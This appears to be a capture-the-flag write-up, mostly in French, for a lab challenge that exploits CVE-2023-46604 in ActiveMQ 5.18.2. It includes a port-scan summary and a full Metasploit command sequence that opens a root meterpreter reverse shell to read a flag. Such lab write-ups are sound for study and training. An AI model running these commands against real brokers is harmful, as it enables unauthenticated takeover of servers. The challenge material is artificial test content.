# Silent Broker : Web · CVE-2023-46604 ActiveMQ RCE

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-383069DBCAD807A4`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: web/broker.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/web/broker.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

ActiveMQ 5.18.2 exposé sur le port OpenWire. CVE-2023-46604 permet une désérialisation non authentifiée qui charge un XML Spring distant et exécute du code arbitraire en root.

## Concept

ActiveMQ 5.18.2 exposé sur le port OpenWire. CVE-2023-46604 permet une désérialisation non authentifiée qui charge un XML Spring distant et exécute du code arbitraire en root.

## Objective

Reproduce the documented solution for Silent Broker : Web · CVE-2023-46604 ActiveMQ RCE and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Exploitation
- Exploitation (command 2)

## Phases

### recon: Reconnaissance

Un scan complet des ports révèle la surface du service : Les protocoles STOMP et MQTT sont accessibles anonymement et confirment la version via le bannière : ActiveMQ 5.18.2. Les files visibles (auth, session, credentials) indiquent le rôle du broker dans l'infrastructure.

**Expected:** 1883/tcp  MQTT
5672/tcp  AMQP
61613/tcp STOMP
61614/tcp STOMP+SSL
61616/tcp OpenWire

### exploitation: Exploitation

CVE-2023-46604 exploite le protocole OpenWire pour forcer le broker à charger un ClassPathXmlApplicationContext depuis une URL contrôlée. L'URL pointe vers un XML Spring qui instancie un bean exécutant une commande système. Le module retourne une erreur Response length mismatch (bannière annonce 338 octets, en livre 337) mais la session s'ouvre quand même. Ne pas interpréter cette erreur comme un échec. La session meterpreter s'ouvre en root. Le flag est dans /opt/activemq/data/flag.txt :

Documented artifact:
use exploit/multi/misc/apache_activemq_rce_cve_2023_46604
set RHOSTS {target_ip}
set RPORT 61616
set TARGET 1
set PAYLOAD cmd/linux/http/x64/meterpreter/reverse_tcp
set LHOST 
set SRVPORT 8899
set ForceExploit true
run

### exploitation: Exploitation (command 2)

CVE-2023-46604 exploite le protocole OpenWire pour forcer le broker à charger un ClassPathXmlApplicationContext depuis une URL contrôlée. L'URL pointe vers un XML Spring qui instancie un bean exécutant une commande système. Le module retourne une erreur Response length mismatch (bannière annonce 338 octets, en livre 337) mais la session s'ouvre quand même. Ne pas interpréter cette erreur comme un échec. La session meterpreter s'ouvre en root. Le flag est dans /opt/activemq/data/flag.txt :

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `web/broker.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/web/broker.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
